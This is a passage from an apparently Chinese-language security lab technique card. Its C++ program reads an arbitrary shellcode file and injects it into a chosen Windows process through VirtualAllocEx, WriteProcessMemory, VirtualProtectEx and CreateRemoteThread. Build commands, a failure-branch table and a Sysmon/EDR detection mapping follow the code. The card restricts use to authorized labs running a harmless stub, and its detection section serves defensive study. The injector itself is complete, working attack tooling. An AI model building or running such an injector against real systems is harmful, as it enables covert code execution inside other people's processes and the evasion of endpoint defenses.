                     err_win(rc == 4 ? "E_PERM" : "E_INTERNAL", "VirtualProtectEx", e), -1, elapsed_ms(t0));
            release_remote(rm);
            return rc;
        }
        emit_log("INFO", "protect.ok", 0,
                 "remote protection changed: old=" + hex_ul(old_protect) + " new=" + hex_ul(PAGE_EXECUTE_READ) +
                     " (PAGE_EXECUTE_READ)",
                 std::string(), -1, elapsed_ms(t0));
    } else {
        // rwx 模式不做 VirtualProtectEx：整个生命周期内该页保持 PAGE_EXECUTE_READWRITE
        emit_log("INFO", "protect.skip", 0,
                 "mode=rwx: page stays PAGE_EXECUTE_READWRITE (0x40); VirtualProtectEx not called");
    }

    // 6. FlushInstructionCache：官方文档建议在写入或修改可执行代码后调用；失败只告警不中止
    if (!FlushInstructionCache(proc.h, rm.base, payload_size)) {
        const DWORD e = GetLastError();
        emit_log("WARN", "flush.warn", 0, "FlushInstructionCache failed; continuing",
                 err_win("E_OK", "FlushInstructionCache", e), -1, -1);
    } else {
        emit_log("INFO", "flush.ok", 0, "remote instruction cache flushed");
    }

    // 7. CreateRemoteThread：入口 = 远程基址，参数 = 远程基址（RCX）；不创建挂起线程，立即运行
    {
        const ULONGLONG t0 = GetTickCount64();
        DWORD tid = 0;
        HANDLE hThread = CreateRemoteThread(proc.h, nullptr, 0, reinterpret_cast<LPTHREAD_START_ROUTINE>(rm.base),
                                            rm.base, 0, &tid);
        if (!hThread) {
            const DWORD e = GetLastError();
            const int rc = (e == ERROR_ACCESS_DENIED) ? 4 : 2;
            emit_log("ERROR", "thread.create_fail", rc, "CreateRemoteThread failed; no thread was created",
                     err_win(rc == 4 ? "E_PERM" : "E_INTERNAL", "CreateRemoteThread", e), -1, elapsed_ms(t0));
            release_remote(rm);
            return rc;
        }
        thread.reset(hThread);
        emit_log("INFO", "thread.created", 0,
                 "remote thread created: tid=" + std::to_string(tid) + " start=" + hex_ul(reinterpret_cast<ULONG_PTR>(rm.base)) +
                     " param=" + hex_ul(reinterpret_cast<ULONG_PTR>(rm.base)),
                 std::string(), -1, elapsed_ms(t0));
    }

    // 8. WaitForSingleObject：多数真实 shellcode 用 ExitThread 或循环，不会返回，所以等待必须有超时
    const ULONGLONG tw = GetTickCount64();
    const DWORD wait = WaitForSingleObject(thread.h, opt.wait_ms);
    const DWORD wait_err = (wait == WAIT_FAILED) ? GetLastError() : 0;
    bool thread_ended = false;
    bool thread_active = false;
    bool have_exit = false;
    DWORD exit_code = 0;

    if (wait == WAIT_OBJECT_0) {
        thread_ended = true;
        emit_log("INFO", "thread.wait", 0, "remote thread signaled", std::string(), -1, elapsed_ms(tw));
    } else if (wait == WAIT_TIMEOUT) {
        emit_log("WARN", "thread.wait", 2,
                 "WaitForSingleObject timed out after " + std::to_string(opt.wait_ms) +
                     " ms; shellcode may not return (ExitThread/loop)",
                 err_code("E_TIMEOUT", "wait timeout"), -1, elapsed_ms(tw));
        // 超时后探测一次：可能在超时边界线程恰好结束
    } else {
        emit_log("ERROR", "thread.wait", 2, "WaitForSingleObject failed",
                 err_win("E_INTERNAL", "WaitForSingleObject", wait_err), -1, elapsed_ms(tw));
    }

    if (!thread_ended) {
        if (GetExitCodeThread(thread.h, &exit_code)) {
            have_exit = true;
            if (exit_code != STILL_ACTIVE) thread_ended = true;  // 线程实际已终止
            else thread_active = true;                           // STILL_ACTIVE=259：仍在运行
        } else {
            // 线程句柄有效却查询失败时保守处理：不知道是否还在执行，不能安全释放代码页
            const DWORD e = GetLastError();
            thread_active = true;
            emit_log("WARN", "thread.probe", 0, "GetExitCodeThread failed; assuming thread may still be running",
                     err_win("E_OK", "GetExitCodeThread", e), -1, -1);
        }
    }

    if (thread_ended) {
        if (!have_exit) {
            if (GetExitCodeThread(thread.h, &exit_code)) have_exit = true;
        }
        if (have_exit) {
            const bool abnormal = (exit_code != 0);
            emit_log(abnormal ? "WARN" : "INFO", "thread.exited", 0,
                     "remote thread exited: code=" + hex_ul(exit_code),
                     abnormal ? err_code("E_OK", "non-zero thread exit code (shellcode return value or exception status)")
                              : std::string(),
                     -1, -1);
        } else {
            emit_log("WARN", "thread.exited", 0, "remote thread signaled but exit code could not be read",
                     std::string(), -1, -1);
        }
        // 线程已终止：远程代码不再执行，可以安全 VirtualFreeEx；随后由守卫关闭线程与进程句柄
        const bool cleanup_ok = release_remote(rm);
        if (wait == WAIT_FAILED) return 2;  // 等待 API 本身失败按内部错误报告，即使线程随后已结束
        return cleanup_ok ? 0 : 2;
    }

    // 线程仍在运行：绝不能 VirtualFreeEx，否则会解除正在执行的代码页，目标进程随即访问冲突崩溃
    (void)thread_active;
    rm.disarm();  // 有意不释放：留给线程自然结束或结束/销毁测试进程时由系统回收
    const int rc = 2;
    const char* code = (wait == WAIT_TIMEOUT) ? "E_TIMEOUT" : "E_INTERNAL";
    emit_log("ERROR", "cleanup.skip", rc,
             "remote thread still active; VirtualFreeEx skipped to avoid unmapping executing code; "
             "terminate or wait for the lab target before rerunning cleanup",
             err_code(code, wait == WAIT_TIMEOUT ? "remote thread did not exit within wait timeout"
                                                    : "remote thread state unknown after wait failure"),
             -1, -1);
    return rc;
}

}  // namespace

int main(int argc, char** argv) {
    CliOptions cli;
    std::string cli_err;
    if (!parse_cli(argc, argv, cli, cli_err)) {
        emit_log("ERROR", "fatal", 1, "argument error", err_code("E_ARG", cli_err));
        return 1;
    }
    if (cli.help) {
        print_usage();
        return 0;
    }

    // 1) 环境变量（CSKF_CONFIG 先决定配置文件路径）
    EnvValues env;
    if (const char* v = std::getenv("CSKF_CONFIG"); v && *v) {
        env.has_config = true;
        env.config_path = v;
    }

    // 2) 解析配置文件路径：--config > CSKF_CONFIG > CSKF_CONFIG_DEFAULT
    std::string config_path;
    bool config_explicit = false;
    if (cli.has_config) { config_path = cli.config_path; config_explicit = true; }
    else if (env.has_config) { config_path = env.config_path; config_explicit = true; }
    else { config_path = CSKF_CONFIG_DEFAULT; }

    JsonConfig jcfg;
    if (int rc = load_json_config(config_path, config_explicit, jcfg); rc != 0) {
        return rc;  // load_json_config 已记录带短码与退出码的 ERROR 日志
    }

    // 3) 读取其余环境变量；数字解析失败按 D02 退出 3（E_VERIFY）
    if (const char* v = std::getenv("CSKF_TARGET_PID"); v && *v) {
        uint32_t parsed = 0;
        if (parse_u32_decimal(v, parsed) != NumResult::Ok) {
            emit_log("ERROR", "fatal", 3, "CSKF_TARGET_PID is not a decimal uint32",
                     err_code("E_VERIFY", "CSKF_TARGET_PID parse failed"));
            return 3;
        }
        env.has_pid = true;
        env.pid = parsed;
    }
    if (const char* v = std::getenv("CSKF_SHELLCODE_FILE"); v && *v) {
        env.has_shellcode = true;
        env.shellcode_file = v;
    }
    if (const char* v = std::getenv("CSKF_LOG_LEVEL"); v && *v) {
        env.has_log_level = true;
        env.log_level = v;
    }

    // 4) 合并：命令行 > 环境变量 > JSON 字段 > 编译期默认宏
    Options opt;
    opt.selftest = cli.selftest;
    opt.mode = cli.mode;
    opt.wait_ms = cli.wait_ms;
    if (cli.has_pid) opt.pid = cli.pid;
    else if (env.has_pid) opt.pid = env.pid;
    else if (jcfg.has_pid) opt.pid = jcfg.pid;
    else opt.pid = CSKF_TARGET_PID_DEFAULT;

    if (cli.has_shellcode) opt.shellcode_file = cli.shellcode_file;
    else if (env.has_shellcode) opt.shellcode_file = env.shellcode_file;
    else if (jcfg.has_shellcode) opt.shellcode_file = jcfg.shellcode_file;
    else opt.shellcode_file = CSKF_SHELLCODE_FILE_DEFAULT;

    std::string log_level;
    if (cli.has_log_level) log_level = cli.log_level;
    else if (env.has_log_level) log_level = env.log_level;
    else if (jcfg.has_log_level) log_level = jcfg.log_level;
    else log_level = CSKF_LOG_LEVEL_DEFAULT;

    // 5) 最终校验：参数类错误退出 1（E_ARG）
    if (opt.pid == 0 || opt.pid == 4 || opt.pid == GetCurrentProcessId()) {
        emit_log("ERROR", "fatal", 1,
                 "target pid rejected: pid=" + std::to_string(opt.pid) + " (0, 4 and current process are invalid)",
                 err_code("E_ARG", "invalid TARGET_PID"), -1, -1);
        return 1;
    }
    std::wstring wshell;
    if (!utf8_to_wide(opt.shellcode_file, wshell) || wshell.size() > kMaxPathChars) {
        emit_log("ERROR", "fatal", 1, "shellcode_file is empty, invalid UTF-8 or longer than 260 characters",
                 err_code("E_ARG", "invalid SHELLCODE_FILE"), -1, -1);
        return 1;
    }
    if (!log_level_valid(log_level)) {
        emit_log("ERROR", "fatal", 1, "log_level must be DEBUG, INFO, WARN or ERROR",
                 err_code("E_ARG", "invalid LOG_LEVEL"), -1, -1);
        return 1;
    }
    g_log_level = level_value(log_level.c_str());

    // 配置加载完成：记录生效配置（不含任何凭据；路径为操作者输入）
    emit_log("INFO", "config.loaded", 0,
             "config loaded: pid=" + std::to_string(opt.pid) + " mode=" +
                 (opt.mode == kModeRwx ? "rwx" : "rw-then-rx") + " wait_ms=" + std::to_string(opt.wait_ms) +
                 " log_level=" + log_level + " payload=" + narrow_to_utf8(wshell.c_str()));
    if (jcfg.unknown_count > 0) {
        emit_log("WARN", "config.unknown", 0,
                 "config: " + std::to_string(jcfg.unknown_count) + " unknown field(s) ignored");
    }

    // 6) 读取并校验 shellcode 文件（非空、≤16 MiB）
    std::vector<uint8_t> payload;
    if (int rc = load_payload(opt.shellcode_file, payload); rc != 0) return rc;

    // 7) 离线自检或实际注入（自检不调用 OpenProcess 及后续任何进程操作 API）
    if (opt.selftest) return run_selftest(opt, payload);
    try {
        return run_inject(opt, payload);
    } catch (const std::exception& e) {
        emit_log("ERROR", "fatal", 2, std::string("unexpected exception: ") + e.what(),
                 err_code("E_INTERNAL", "exception"));
        return 2;
    } catch (...) {
        emit_log("ERROR", "fatal", 2, "unexpected non-standard exception", err_code("E_INTERNAL", "exception"));
        return 2;
    }
}
```
条件：仅在已授权隔离靶场、自有测试虚拟机或自有测试进程使用；运行前用 `Get-Process -Id <TARGET_PID>` 确认目标是自建测试进程，确认 `<SHELLCODE_FILE>` 是自备无害桩（如 `31 C0 C3`）；默认 `--mode rw-then-rx` 会调用 `VirtualProtectEx`，`--mode rwx` 会留下私有 RWX 页；不得对系统关键进程、第三方进程、生产主机或他人设备运行，不得把真实 C2 shellcode 放入 `<SHELLCODE_FILE>`。
检测/噪声：一次运行会产生 `OpenProcess`（Sysmon 10，掩码 `0x43A`）、若干进程内存操作、`CreateRemoteThread`（Sysmon 8）；`rw-then-rx` 额外产生一次保护变更调用；不产生目标模块加载（Sysmon 7）；程序自身只读 shellcode 文件与写 `stderr` 日志，不落盘到目标。具体观测见「对应检测观测」。

构建：`cl /nologo /EHsc /std:c++17 /utf-8 /W3 /O2 CreateRemoteThread写Shellcode.cpp kernel32.lib`（MSVC 19.3x，VS 2022 17.x x64 开发者命令提示符；Windows SDK 10.0.22621；输出 `CreateRemoteThread写Shellcode.exe`，编译产物不提交；MinGW-w64 语法检查：`g++ -std=c++17 -Wall -Wextra -fsyntax-only CreateRemoteThread写Shellcode.cpp`）。

本机验证说明：本机未安装 MSVC `cl`（`where cl` 无结果，`vswhere.exe -latest -products *` 无安装实例），未执行 MSVC 构建；本机有 MinGW-w64 `g++` 16.1.0（MSYS2 UCRT64）。在系统临时目录对同一源码执行 `g++ -std=c++17 -Wall -Wextra -fsyntax-only` 通过、无警告；加 `-O2` 编译临时可执行文件后，只运行了 `--help` 与 `--selftest` 离线自检（不调用 `OpenProcess`，不注入任何进程，未启动任何测试子进程或载荷）。离线自检覆盖 23 组用例并全部与预期一致：默认 `rw-then-rx` 与 `--mode rwx` 自检退出 0；JSON 配置、环境变量与命令行覆盖顺序生效（`--pid` > `CSKF_TARGET_PID` > 配置 > 默认）；未知 JSON 字段忽略并告警；文件不存在退出 1、空文件与超过 16 MiB 退出 3、路径超 260 字符退出 1；未知参数、非法 `--mode`、越界 `--wait-ms`、非十进制 `--pid`、PID 0/4 退出 1；`CSKF_TARGET_PID=abc` 退出 3；显式配置不存在退出 1；JSON 语法错误、BOM、重复键、字段类型不符退出 3；非法日志级别退出 1；另手工验证顶层数组与非 UTF-8 配置退出 3、缺值参数退出 1、`--log-level ERROR` 时 INFO 日志不输出且退出 0。全部 `stderr` 行均由 Python `json.loads` 解析为含固定字段的 JSON 对象，退出码与短码一致。临时源码副本、可执行文件、测试桩与配置文件均放在系统临时目录并已删除；本卡未做实机注入、未采集 Sysmon/EDR 事件，证据状态保持「文档核对」。

## 预期行为与失败分支

正常链路（`rw-then-rx`）：解析命令行与配置并校验 → 读取 `<SHELLCODE_FILE>` 并检查 1 B–16 MiB → `OpenProcess(0x43A, FALSE, pid)`（`openprocess.ok`）→ `IsWow64Process2` 分别取当前进程与目标的机器类型，二者有效值均为 `0x8664`（`arch.ok`）→ `VirtualAllocEx(NULL, size, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE)` 得到远程基址（`alloc.ok`）→ `WriteProcessMemory` 写入全部字节并核对 `written == size`（`write.ok`）→ `VirtualProtectEx(base, size, PAGE_EXECUTE_READ, &old)` 成功且 `old=0x4`（`protect.ok`）→ `FlushInstructionCache`（`flush.ok` 或 `flush.warn`）→ `CreateRemoteThread(NULL, 0, base, base, 0, &tid)`（`thread.created`）→ `WaitForSingleObject(hThread, wait_ms)` 返回 `WAIT_OBJECT_0`（`thread.wait`）→ `GetExitCodeThread` 取退出码（`thread.exited`）→ `VirtualFreeEx(base, 0, MEM_RELEASE)`（`cleanup.freed`）→ 线程与进程句柄由守卫 `CloseHandle`，进程退出 0。`rwx` 模式第 4 步后不调用 `VirtualProtectEx`，记 `protect.skip`，其余顺序相同。无害桩 `31 C0 C3` 预期让远程线程立即返回、线程退出码为 `0x0`。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| 权限不足（`OpenProcess` 返回 `ERROR_ACCESS_DENIED`，如普通用户打开高完整性/管理员进程或未启用所需特权） | 记 `openprocess.fail`，未分配远程内存、未改目标，关闭空句柄退出 | 4 | `E_PERM` |
| PID 非法：命令行 `--pid 0`、`4`、当前进程 PID 或非十进制 | 配置合并后校验阶段拒绝；不调用 `OpenProcess` | 1 | `E_ARG`（`fatal`） |
| PID 非法：`CSKF_TARGET_PID=abc` | 环境变量数字解析失败（D02 第 3.2 节） | 3 | `E_VERIFY`（`fatal`） |
| 位数不匹配：注入端非 x64（如 32 位编译）或目标为 WOW64/32 位/其他架构 | `IsWow64Process2` 后比较有效机器类型，记 `arch.fail`；不调用 `VirtualAllocEx` | 3 | `E_VERIFY` |
| 目标受保护/PPL：`OpenProcess` 无法取得 `PROCESS_VM_WRITE`、`PROCESS_CREATE_THREAD`、`PROCESS_VM_OPERATION` 等权限 | 一般返回 `ERROR_ACCESS_DENIED`，记 `openprocess.fail` 退出；本卡不做绕过。System/CSRSS 同样按 `OpenProcess` 文档返回 `ERROR_ACCESS_DENIED` | 4 | `E_PERM` |
| 目标启用 ACG/动态代码策略（`ProcessDynamicCodePolicy`） | 文档说明该策略禁止生成动态代码或修改现有可执行代码；本卡未实测，预期可能在 `VirtualAllocEx`/`VirtualProtectEx` 失败或在目标中触发异常，按实际 `GetLastError` 或线程退出码记录 | 4 或 2 或线程异常 | 按返回错误归类 |
| shellcode 文件为空（0 字节） | `payload.load` 记错误，未打开进程 | 3 | `E_VERIFY` |
| shellcode 文件超过 16 MiB | `GetFileSizeEx` 后直接拒绝，不读入内存 | 3 | `E_VERIFY` |
| shellcode 文件不存在 | `CreateFileW` 返回 `ERROR_FILE_NOT_FOUND`/`ERROR_PATH_NOT_FOUND`，记 `payload.load` | 1 | `E_NOT_FOUND` |
| shellcode 文件读取被拒（`ERROR_ACCESS_DENIED`） | 记 `payload.load`，未打开进程 | 4 | `E_PERM` |
| shellcode 路径为空、非法 UTF-8 或超过 260 字符 | 参数校验阶段拒绝，记 `fatal` | 1 | `E_ARG` |
| shellcode 读取期间 I/O 错误或被并发截断（读到 0 字节） | 清空部分缓冲，记 `payload.load`，未打开进程 | 2 | `E_INTERNAL` |
| `VirtualAllocEx` 失败：`ERROR_ACCESS_DENIED` | 记 `alloc.fail`，关闭进程句柄退出；未写入、未建线程 | 4 | `E_PERM` |
| `VirtualAllocEx` 失败：内存不足等其他错误 | 记 `alloc.fail`，错误码与短名写入 `err` | 2 | `E_INTERNAL` |
| `WriteProcessMemory` 失败：拒绝访问 | 记 `write.fail`，`VirtualFreeEx` 释放已分配页，关闭进程句柄 | 4 | `E_PERM` |
| `WriteProcessMemory` 失败：其他错误（如目标进程已终止、地址不可访问） | 记 `write.fail` 并释放远程内存、关闭句柄 | 2 | `E_INTERNAL` |
| `WriteProcessMemory` 返回成功但 `written < size`（短写） | 记 `write.fail`，释放远程内存、关闭句柄，不建线程 | 3 | `E_VERIFY` |
| `VirtualProtectEx` 失败（仅 `rw-then-rx`）：拒绝访问 | 记 `protect.fail`，页保持 `PAGE_READWRITE`（不改为 RX），程序立即 `VirtualFreeEx` 释放并关闭句柄；不创建远程线程，不降级为在 RW 页上执行；若释放失败且目标仍存活，页留在目标中但仍不可执行 | 4 | `E_PERM` |
| `VirtualProtectEx` 失败：其他错误 | 记 `protect.fail` 并释放远程页、关闭句柄，按本次错误归类返回；随后 `VirtualFreeEx` 若也失败（目标仍存活）只记 `cleanup.freed` ERROR，不覆盖主错误退出码 | 2 | `E_INTERNAL` |
| 旧保护恢复说明 | `rw-then-rx` 成功时把 `old_protect` 记入 `protect.ok`；随后线程结束即 `MEM_RELEASE` 整块释放，不再单独恢复旧保护。若改造成保留页的变体，应在 `VirtualFreeEx` 前以 `VirtualProtectEx(..., old_protect, &dummy)` 恢复并检查返回值 | — | — |
| `FlushInstructionCache` 失败 | 仅记 `flush.warn`，继续调用 `CreateRemoteThread`；文档建议在生成/修改代码后刷新指令缓存，失败时 CPU 可能执行旧缓存但本卡不中止 | 不改变主流程 | `WARN`，`E_OK` |
| `CreateRemoteThread` 失败：拒绝访问 | 记 `thread.create_fail`，`VirtualFreeEx` 释放远程页，关闭进程句柄 | 4 | `E_PERM` |
| `CreateRemoteThread` 失败：其他错误（如线程/内存资源不足） | 记 `thread.create_fail`，释放远程页、关闭句柄；错误码写入 `err` | 2 | `E_INTERNAL` |
| `CreateRemoteThread` 返回成功但起始地址实际不可执行 | 按 `CreateRemoteThread` 文档，该函数即使 `lpStartAddress` 指向数据或不可访问也可能成功，线程真正运行时才发生异常并终止；本卡先写入并设置可执行保护后才调用，以降低该风险，但不能仅凭函数返回成功判断执行成功，需看 `WaitForSingleObject`/`GetExitCodeThread` 与目标状态 | 线程异常时见后行 | `thread.exited` 退出码非 0、`WARN` |
| 等待超时且线程仍在运行（`WAIT_TIMEOUT`，`GetExitCodeThread` 返回 `STILL_ACTIVE=259`） | 记 `thread.wait` WARN；**不调用 `VirtualFreeEx`**（正在执行的代码页被释放会令目标崩溃），记 `cleanup.skip`，`rm` 守卫解除，关闭线程与进程句柄；远程内存留在目标中，直到线程自然结束或测试进程被结束/销毁 | 2 | `E_TIMEOUT` |
| 等待超时后探测发现线程已结束（超时边界竞态） | 按已结束路径读取退出码、释放远程内存；成功则退出 0，日志保留 `thread.wait` WARN 与 `thread.exited` | 0 | `E_OK` |
| 线程退出码恰为 `259`（`STILL_ACTIVE`） | 按 `GetExitCodeThread` 文档该值存在歧义；本卡按「仍可能运行」保守处理，跳过释放并退出 2，不会误释放正在执行的页 | 2 | `E_TIMEOUT` 或 `E_INTERNAL` |
| `WaitForSingleObject` 返回 `WAIT_FAILED` | 记 `thread.wait` ERROR 与 `GetLastError`；探测线程状态：已结束则清理后返回 2，仍运行则记 `cleanup.skip` 并返回 2 | 2 | `E_INTERNAL` |
| 目标进程在等待期间退出 | 线程随进程终止，线程对象进入有信号状态（`WAIT_OBJECT_0`）或超时探测得到非 `STILL_ACTIVE` 退出码；`GetExitCodeThread` 可能返回线程或进程退出值；随后 `VirtualFreeEx` 若失败，`GetExitCodeProcess` 判定进程已退出，记 WARN `cleanup.freed` 并按系统已回收处理，退出 0；若进程仍存活却释放失败，则记 ERROR 并退出 2 | 0（或释放失败时 2） | `E_OK`/`E_INTERNAL` |
| 线程结束但退出码非 0 | 释放远程内存并退出 0；`thread.exited` 记 WARN 与 `code=0x...`，多为 shellcode 指定的 `ExitThread` 退出码或异常状态，供排查 | 0 | `E_OK`（`WARN`） |
| shellcode 崩溃目标（非法指令、访问冲突且目标未处理） | 远程线程异常终止，Windows 默认异常处理终止目标进程；`WaitForSingleObject` 因线程终止返回 `WAIT_OBJECT_0`；`GetExitCodeThread` 返回异常/进程终止状态（如 `0xC0000005`）；`VirtualFreeEx` 通常失败，`GetExitCodeProcess` 显示进程已退出 → 记 WARN 并退出 0。目标侧会出现 Application Error/Windows Error Reporting、进程终止与可能的崩溃转储；若系统配置了 WER LocalDumps，转储包含该私有 RX/RWX 区域与远程线程栈 | 0（等待 API 失败时为 2） | `E_OK`（`WARN`，`thread.exited code=0xC0000005` 等） |
| 清理顺序 | 正常路径：`VirtualFreeEx(hProcess, base, 0, MEM_RELEASE)` → `CloseHandle(hThread)` → `CloseHandle(hProcess)`。源码中守卫声明顺序为 `proc → thread → rm`，析构按 `rm → thread → proc` 逆序执行，异常栈展开时也会先尝试释放远程内存再关句柄；线程仍活跃时先 `disarm` 远程守卫，确保不释放正在执行的页 | — | `cleanup.freed`/`cleanup.skip` |
| `--selftest` | 只做参数/配置合并、shellcode 文件读取与长度校验、模式选择、日志 JSON 行自检；不调用 `OpenProcess`/`VirtualAllocEx`/`CreateRemoteThread`，不启动子进程或载荷；成功后退出 0 | 0 | `selftest.begin`/`selftest.log`/`selftest.ok` |
| 配置文件错误 | 显式 `--config` 不存在或不可读退出 1（`E_ARG`）；JSON 语法错误、非 UTF-8、BOM、重复键、顶层非对象、空文件、超 1 MiB 退出 3（`E_JSON`）；字段类型不符退出 3（`E_VERIFY`）；未知字段忽略并记一次 `config.unknown` WARN（只计数） | 1/3 | `E_ARG`/`E_JSON`/`E_VERIFY` |
| 日志级别过滤 | 低于 `<LOG_LEVEL>` 的日志不输出；例如 `--log-level ERROR` 时成功流程在 `stderr` 无输出但退出码仍为 0；错误日志总为 `ERROR` 级别可见 | — | — |

## 对应检测观测

以下观测点按 Microsoft 官方文档与库内检测资料整理；本卡只做了 MinGW 语法检查与 `--selftest` 离线自检，未在真实 Sysmon、EDR 或隔离靶场采集事件，字段命中条件与阈值需在隔离靶场按 D15/D16 核对后回填。库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)。

- **Sysmon 事件 ID 10（ProcessAccess）**：记录一个进程打开另一个进程，字段包括 `SourceImage`、`TargetImage`、`GrantedAccess`、`CallTrace` 等；官方说明该事件噪声大，通常只在配置过滤规则后启用。本卡 `OpenProcess` 只请求一次，掩码为 `0x43A` = `PROCESS_CREATE_THREAD`(0x2) | `PROCESS_VM_OPERATION`(0x8) | `PROCESS_VM_READ`(0x10) | `PROCESS_VM_WRITE`(0x20) | `PROCESS_QUERY_INFORMATION`(0x400)，对应 `SourceImage` 为本卡程序、`TargetImage` 为 `<TARGET_PID>` 的自建测试进程。常见 `GrantedAccess` 判读：`0x1FFFFF` 为现代 `PROCESS_ALL_ACCESS`（`STANDARD_RIGHTS_REQUIRED 0xF0000 | SYNCHRONIZE 0x100000 | 0xFFFF`），`0x1F1FFF` 在此基础上含 `QUERY_LIMITED_INFORMATION`(0x1000) 且不含 0x2000 以上高位，库内 LSASS/句柄转储规则用到该值；`0x1F0FFF` 为低 12 位 `0xFFF` 加 `SYNCHRONIZE` 与标准权限位，包含 `CREATE_THREAD`/`VM_OPERATION`/`VM_WRITE`/`VM_READ`/`DUP_HANDLE` 等但缺 `0x1000` 及以上位，是旧式「接近全权限」写法；`0x28` = `VM_OPERATION(0x8) | VM_WRITE(0x20)`，再并 `0x2`（`CREATE_THREAD`）或 `0x10`（`VM_READ`）、`0x40`（`DUP_HANDLE`）是注入链常见组合。库内 `模块化Sysmon检测配置-olafhartong` 的 `10_process_access` 规则使用 `SourceImage`、`TargetImage`、`GrantedAccess` 与 `CallTrace`（如 `CallTrace` 不以 `ntdll.dll` 等系统模块开头，用于识别直接系统调用类调用栈）。注意本卡请求的 `0x43A` 属于最小权限组合，若只看 `0x1F0FFF`/`0x1FFFFF` 白名单式高掩码会漏报；应按「`VM_WRITE` + `VM_OPERATION` + `CREATE_THREAD` 组合出现在非调试场景」并关联同一 `SourceImage` 的后续内存分配与线程创建。
- **Sysmon 事件 ID 8（CreateRemoteThread）**：记录一个进程在另一进程创建线程，官方文档说明其为低量高信号事件，并列出 `StartAddress`、`StartModule`、`StartFunction`，其中 `StartModule`/`StartFunction` 是推断值，起始地址位于已加载模块或已知导出之外时可能为空。本卡两种模式都会产生该事件：`SourceImage` 为本卡程序、`TargetImage` 为测试目标；`StartAddress` 等于 `VirtualAllocEx` 返回的远程私有地址（与 `alloc.ok`/`thread.created` 日志中的地址一致，位于任何已加载模块范围之外），`StartModule`/`StartFunction` 预期为空或无法解析；源进程的 `OpenProcess` 掩码、`VirtualAllocEx` 分配大小与 `StartAddress` 所在区域可通过同一时间窗与事件 10 关联。仅凭事件 8 无法区分 `rwx` 与 `rw-then-rx`，需结合内存页属性或 `VirtualProtectEx` 遥测。
- **Sysmon 事件 ID 7（ImageLoad）**：官方文档说明事件 7 记录 DLL 或可执行映像加载到进程，默认禁用且数据量大。shellcode 写入匿名私有内存，不经加载器映射为映像节，不在 PEB 模块列表中，因此不会产生以该 shellcode 为 `ImageLoaded` 的事件 7；目标进程的模块清单相对注入前不变。事件 7 缺失不能证明没有注入，反之 DLL 注入类卡（R-C2X-14）才会以 `ImageLoaded` 出现。字段名以 `sysmon64 -s` 输出与库内配置为准（如 `Image`、`ImageLoaded`、`Hashes`、`Signed`、`SignatureStatus`）。
- **内存扫描（私有 RWX/RX 无映像可执行页）**：用 `VirtualQueryEx`（需 `PROCESS_QUERY_INFORMATION`）遍历目标地址空间，`MEMORY_BASIC_INFORMATION` 返回 `State`、`Protect`、`Type` 与 `AllocationBase`。本卡分配属于 `MEM_COMMIT`、“`MEM_PRIVATE`”类型，不是 `MEM_IMAGE`/`MEM_MAPPED`：`rwx` 模式下自 `alloc.ok` 到 `cleanup.freed` 一直为 `PAGE_EXECUTE_READWRITE`，按可写可执行私有页扫描直接命中；`rw-then-rx` 模式下写入阶段为 `PAGE_READWRITE`（可被内存内容扫描读取但不属可执行页），`protect.ok` 之后为 `PAGE_EXECUTE_READ`，属于「无映像可执行页」（有执行权限但不对应任何已加载模块/映像节），按私有可执行页或「可执行页不在模块范围内」扫描仍会命中，只是不再带写权限。时序窗口：正常无害桩返回后本卡很快释放，页存在时间很短，轮询式扫描可能错过；若 shellcode 不返回（超时分支）或目标长期运行，页会保留到线程结束或目标退出，扫描可见性大幅提高。扫描工具还需只读打开目标（`PROCESS_QUERY_INFORMATION` 与 `PROCESS_VM_READ`）并具备相应权限，操作应在授权隔离靶场或 EDR 自身传感器内进行。
- **`VirtualProtectEx` 遥测**：Sysmon 标准事件没有单独的「改内存保护」事件；`VirtualProtectEx` 的可见性取决于采集能力：用户态 API 钩子可记录调用参数（新保护 `PAGE_EXECUTE_READ`、旧保护 `PAGE_READWRITE`、地址与大小），内核回调或受保护的 ETW-TI 提供程序可观察 `NtProtectVirtualMemory`。库内[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)指出 ETW-TI（`Microsoft-Windows-Threat-Intelligence`）需要专用消费者与内核许可，普通 ETW 会话默认收不到，不能当作默认可见。因此「`rw-then-rx` 多一次保护变更遥测」只在具备上述采集能力的 EDR 上成立；没有该遥测时，区分两种模式只能靠内存页属性扫描。
- **EDR 调用链关联**：把同一源进程在短时间内的 `OpenProcess(0x43A)`（Sysmon 10）→ `VirtualAllocEx`/`WriteProcessMemory`（ETW-TI 或用户态钩子可见 `NtAllocateVirtualMemory`/`NtWriteVirtualMemory` 或 API 调用）→ `VirtualProtectEx`（仅 `rw-then-rx`）→ `FlushInstructionCache` → `CreateRemoteThread`（Sysmon 8）→ `WaitForSingleObject`/`VirtualFreeEx` 串成时间线；判读重点是目标不是调试器子进程、起始地址落在刚分配的私有区域内、分配大小与写入长度一致、源进程随后立即退出。本卡 `openprocess.ok`、`alloc.ok`、`write.ok`、`protect.ok`/`protect.skip`、`thread.created`、`cleanup.freed` 日志中的 PID、地址、长度与时间顺序可与主机遥测对照（日志在 `stderr`，不进入目标进程）。
- **目标进程后续行为与崩溃转储**：无害桩只让远程线程返回，目标进程无可见副作用（除上述内存/线程事件）；真实恶意 shellcode 的后续行为随载荷而定，不在本卡范围。若 shellcode 崩溃目标，目标进程终止（Sysmon 5 ProcessTerminated，Windows Application 日志的 Application Error 事件 1000 与 Windows Error Reporting 可能记录）；若靶场开启 WER LocalDumps 或手动抓取转储，转储中可见私有 RX/RWX 区域、远程线程栈与起始地址，可用于离线复核。本卡程序日志会在 `thread.exited` 给出线程退出码（如 `0xC0000005`），`cleanup.freed` 可能因目标已退出而记 WARN。
- **本程序自产日志与进程创建**：工具进程启动时若有 Sysmon 1/4688，`CommandLine` 含 `--pid`、`--shellcode`、`--mode` 等参数，`Image` 为自建工具路径；日志行事件顺序与上表一致。工具不向目标写文件、不建立网络连接、不写注册表、不创建服务或计划任务。
